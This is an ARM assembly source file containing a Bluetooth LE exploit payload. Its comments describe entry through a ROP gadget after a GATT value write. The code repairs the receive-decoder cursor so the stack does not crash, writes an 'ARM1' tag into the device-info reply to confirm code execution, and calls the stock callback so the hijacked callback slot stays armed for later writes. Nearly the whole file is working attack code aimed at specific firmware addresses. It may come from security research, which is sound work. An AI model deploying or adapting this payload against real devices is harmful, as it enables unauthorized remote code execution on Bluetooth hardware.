.syntax unified
.arm
.global _start

/* Install-confirmation payload (v2). Entered via gadget 0x2F8A7 with r3
 * pointing at the start of this payload inside the GATT value. The event
 * from the GATT dispatcher is at entry_sp + 0xC.
 *
 * 1. Redirect the receive decoder's destination cursor away from the GATT
 *    callback slot: state->dest = [0x405E28] + 0x7F0 (a safe staging spot
 *    deep inside the 0x808-byte assembled packet buffer). Without this
 *    step the forwarded frame below is decoded straight onto 0x3F9284,
 *    nulling the callback and corrupting BLE stack globals behind it.
 * 2. Write the ASCII tag "ARM1" to the 22-byte device-info reply source
 *    at 0x405E10 so the reply confirms code execution.
 * 3. Forward the CRC-valid 20-byte device-info request appended after
 *    this payload by calling the stock callback 0x82EE5 directly, so the
 *    GATT callback slot keeps holding the gadget for the next write.
 */
_start:
    push    {r4, r5, lr}
    /* 1. fix the receive cursor */
    ldr     r4, =0x00405e2c
    ldr     r4, [r4]                /* r4 = receive state object      */
    ldr     r5, =0x00405e28
    ldr     r5, [r5]                /* r5 = assembled packet buffer P */
    add     r5, r5, #0x7f0
    str     r5, [r4, #0x14]         /* state->dest = P + 0x7F0        */
    /* 2. reply marker */
    ldr     r4, =0x00405e10
    ldr     r5, =0x314d5241         /* "ARM1" little-endian           */
    str     r5, [r4]
    /* 3. forward the appended 20-byte request through the stock path */
    add     r4, sp, #24             /* event = sp + 12 + 0xC          */
    add     r1, r3, #(frame - _start)
    str     r1, [r4, #16]           /* event->data = payload + frame  */
    mov     r2, #20
    strh    r2, [r4, #12]           /* event->len  = 20               */
    mov     r0, r4
    ldr     r5, =0x00082ee5
    blx     r5                      /* stock callback (Thumb), direct */
    pop     {r4, r5, pc}
    .ltorg
frame:
    /* The host appends a CRC-valid 20-byte device-info request here. */
